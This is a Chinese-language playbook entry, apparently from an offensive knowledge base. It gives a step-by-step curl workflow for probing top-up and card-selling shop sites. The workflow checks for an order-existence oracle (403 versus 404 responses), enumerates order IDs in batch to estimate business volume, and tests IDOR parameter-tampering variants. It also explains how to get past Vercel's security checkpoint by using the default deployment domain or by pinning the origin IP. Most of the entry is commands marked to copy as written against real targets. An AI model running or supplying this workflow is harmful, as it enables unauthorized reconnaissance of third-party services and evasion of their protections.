## 用途
判定代充/发卡/商城类自研站点是否把「订单存在但非本人」与「订单不存在」用不同状态码+文案分开回吐，从而形成零成本订单量级枚举 oracle。本条同时是一份「读侧 IDOR 证否」的标准动作模板。

## 前置条件
1. 任意自注册账号的会话 Cookie（本站走一次性邮箱：`/api/auth/send-verification` → 收真码 → `/api/auth/verify-email` → `/api/auth/signup` → `/api/auth/login`，零成本、无图形码）。
   - 同族站点该开号链见 kb#27260；主域被 Vercel Security Checkpoint 403 时先用同 deployment 的 `<project>.vercel.app` 默认域，见 kb#27256。
2. 通道：`curl --noproxy '*'` 直连；主域被边缘质询时可 `--resolve <host>:443:<源站IP>` 钉源站。
3. 请求节奏 ≥2s，避免把限流误判成业务分叉。

## 复现步骤（照抄）
```bash
H='https://www.<target>'
CK='sb-<project>-auth-token=base64-<本人会话>'   # 或 -b jar.txt
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 归属基线（必须做）：本人名下订单清单与总数
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" \
  "$H/api/users/orders?page=1&limit=50"
#   期望 200，记下 pagination.total 与全部 id —— 这是后面「他人单」判定的唯一权威依据

# 1) 本人单正控（证明端点正常回吐敏感投影）
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" \
  "$H/api/payment/order?orderId=<本人单id>" -w '\n[%{http_code} %{size_download}]\n'
#   期望 200，含 orderNumber/amount/status/user.email

# 2) 他人单（不在第 0 步清单里的 id）
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" \
  "$H/api/payment/order?orderId=<他人单id>" -w '\n[%{http_code} %{size_download}]\n'
#   期望 403 / 51B / {"success":false,"message":"无权访问此订单"}

# 3) 不存在单（大数）
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" \
  "$H/api/payment/order?orderId=9999999" -w '\n[%{http_code} %{size_download}]\n'
#   期望 404 / {"success":false,"message":"订单不存在"}

# 4) 三轮复测（间隔 ≥2s）确认不是抖动/WAF 伪造
for i in 1 2 3; do
  for id in <他人单id> <本人单id> 9999999; do
    printf 'r%s id=%s -> ' "$i" "$id"
    curl -sk --noproxy '*' -o /dev/null -A "$UA" -H "Cookie: $CK" \
      -w '%{http_code}\n' "$H/api/payment/order?orderId=$id"
    sleep 2
  done
done

# 5) 第二端点交叉确认（站点级统一实现，而非单端点偶然）
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" "$H/api/orders/<他人单id>"   # 403 无权访问此订单
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" "$H/api/orders/9999999"       # 404 订单不存在
```

批量抽样（估值用，勿做全量爬）：
```bash
for id in $(seq 14640 14660); do
  c=$(curl -sk --noproxy '*' -o /dev/null -A "$UA" -H "Cookie: $CK" -w '%{http_code}' \
      "$H/api/payment/order?orderId=$id"); echo "$id $c"; sleep 2
done
# 403 计为「存在但非本人」，404 计为空洞，200 计为本人单；按段抽样估总量与增速
```

## 判据
- **成立三件套**：① 他人单 403 且文案专属、响应体无 `data` 字段（本例 51 字节）；② 不存在单 404 且文案不同（「订单不存在」）；③ 同一组合三轮一致 + 第二端点同构复现。
- **归属口径**：必须先打 `/api/users/orders` 拿到本人订单全集，凡不在清单内又回 403 的才是「他人单」。只凭 id 段相邻推断会把同邮箱/同批次单误判成 IDOR。
- **影响边界（不超卖）**：只有「该 id 是否存在」这一比特；不返回 orderNumber/amount/user.email/productKey/plan 任何字段，故**读侧 IDOR 阴性**，只能用于业务量级推断。

## 失败/误判的常见原因
- **401「请先登录」**：Cookie 没带上或已过期（Supabase token 刷新失败）——先复打 `/api/users/orders` 自证会话。
- **参数名必须精确 `orderId`**：`orderNumber=` / `id=` / `order_id=` / `OrderId=` 一律 400「订单ID格式不正确」。
- **数组/重复参数不构成绕过**：`orderId[]=` → 400；`orderId=A&orderId=B` → 403，说明取第一个值并按第一个值鉴权，无解析歧义。
- **数值归一化不构成绕过**：`014647` / `%2B14647` / `14647%20` / `14647.0` / `0x3937` / `1.4647e4` 全 403（服务端先归一化再判归属，鉴权与查询解析口径一致）；`14647%00` / `14647%2f` → 400。这些变体全灭正是「鉴权实现正确」的正面证据，不要当成绕过失败而反复试。
- **路径/方法变形不存在**：`/api/payment/order/14647`、`/api/payment/orders` → 404（x-matched-path: /404）；`/api/orders/status?orderId=`、`/api/orders/query?orderId=` → 400 且 x-matched-path: /api/orders/[id]（Next 动态路由误命中，非独立端点）；`POST /api/payment/order` → 405。
- **走代理得 403/000**：Vercel 边缘会改写，必须 `--noproxy '*'`；主域被 checkpoint 拦时换默认部署域或钉源站 IP。